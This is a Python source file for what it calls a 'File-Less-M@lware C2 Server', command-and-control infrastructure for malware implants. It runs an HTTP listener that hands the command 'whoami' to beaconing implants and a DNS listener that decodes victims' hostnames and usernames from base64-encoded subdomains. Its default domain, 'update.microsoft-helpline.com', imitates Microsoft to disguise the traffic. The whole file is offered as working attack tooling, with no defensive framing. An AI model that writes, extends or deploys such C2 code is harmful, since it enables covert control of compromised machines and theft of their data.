#!/usr/bin/env python3
"""
File-Less-M@lware C2 Server
Listens for DNS and HTTPS beacons from implants.
"""

import asyncio
import argparse
import json
import base64
import datetime
import logging
from http.server import HTTPServer, BaseHTTPRequestHandler
from dnslib import DNSRecord, RR, A, TXT
import socketserver
import threading
import socket

logging.basicConfig(level=logging.INFO, format='[%(asctime)s] %(message)s')
log = logging.getLogger('SkynetFC-C2')

class C2Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        if '/api/telemetry' in self.path:
            client_ip = self.client_address[0]
            log.info(f"[BEACON] {client_ip} -> {self.path}")

            # Extract hostname from User-Agent or path
            # Return C2 command if pending
            response = "<c2>whoami</c2>"

            self.send_response(200)
            self.send_header('Content-Type', 'text/html')
            self.end_headers()
            self.wfile.write(response.encode())
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, format, *args):
        pass  # Suppress default logging

class ThreadedHTTPServer(socketserver.ThreadingMixIn, HTTPServer):
    allow_reuse_address = True

def start_http_server(host='0.0.0.0', port=443):
    log.info(f"[C2] Starting HTTPS server on {host}:{port}")
    server = ThreadedHTTPServer((host, port), C2Handler)
    server.serve_forever()

def dns_beacon_handler(data: str, source_ip: str):
    """Process DNS beacon data - subdomain contains encoded system info"""
    try:
        # Extract subdomain before the C2 domain
        decoded = base64.b64decode(data + '=' * (4 - len(data) % 4)).decode('utf-8', errors='ignore')
        parts = decoded.split('|')
        if len(parts) >= 2:
            log.info(f"[IMPLANT] Hostname: {parts[0]} | User: {parts[1]} | IP: {source_ip}")
        else:
            log.info(f"[IMPLANT] Raw: {decoded} | IP: {source_ip}")
    except:
        log.info(f"[DNS] Beacon from {source_ip}: {data[:40]}...")

def start_dns_server(host='0.0.0.0', port=53, domain='update.microsoft-helpline.com'):
    """Simple DNS server to capture beacon queries"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind((host, port))
    log.info(f"[C2] DNS server listening on {host}:{port} for domain: {domain}")

    while True:
        try:
            data, addr = sock.recvfrom(1024)
            request = DNSRecord.parse(data)
            qname = str(request.q.qname)

            if domain in qname:
                # Extract subdomain (encoded data)
                subdomain = qname.replace(f'.{domain}.', '').split('.')[0]
                dns_beacon_handler(subdomain, addr[0])

                # Reply with NXDOMAIN (normal behavior)
                reply = request.reply()
                sock.sendto(reply.pack(), addr)
        except Exception as e:
            log.error(f"[DNS] Error: {e}")

def main():
    parser = argparse.ArgumentParser(description='File-Less-M@lware C2 Server')
    parser.add_argument('--http-port', type=int, default=443, help='HTTPS callback port')
    parser.add_argument('--dns-port', type=int, default=53, help='DNS listener port')
    parser.add_argument('--domain', default='update.microsoft-helpline.com', help='C2 domain')
    parser.add_argument('--host', default='0.0.0.0', help='Bind address')
    args = parser.parse_args()

    print("""
    ╔══════════════════════════════════════════╗
    ║   File-Less-M@lware C2 Server v1.0      ║
    ║    Advanced File-Less-M@lware Framework  ║
    ╚══════════════════════════════════════════╝
    """)

    log.info(f"Domain: {args.domain}")
    log.info(f"HTTP: {args.host}:{args.http_port}")
    log.info(f"DNS:  {args.host}:{args.dns_port}")
    log.info("Waiting for beacons...\n")

    # Start HTTP server in background thread
    http_thread = threading.Thread(target=start_http_server, args=(args.host, args.http_port), daemon=True)
    http_thread.start()

    # Start DNS server in foreground
    try:
        start_dns_server(args.host, args.dns_port, args.domain)
    except KeyboardInterrupt:
        log.info("Shutting down...")

if __name__ == '__main__':
    main()
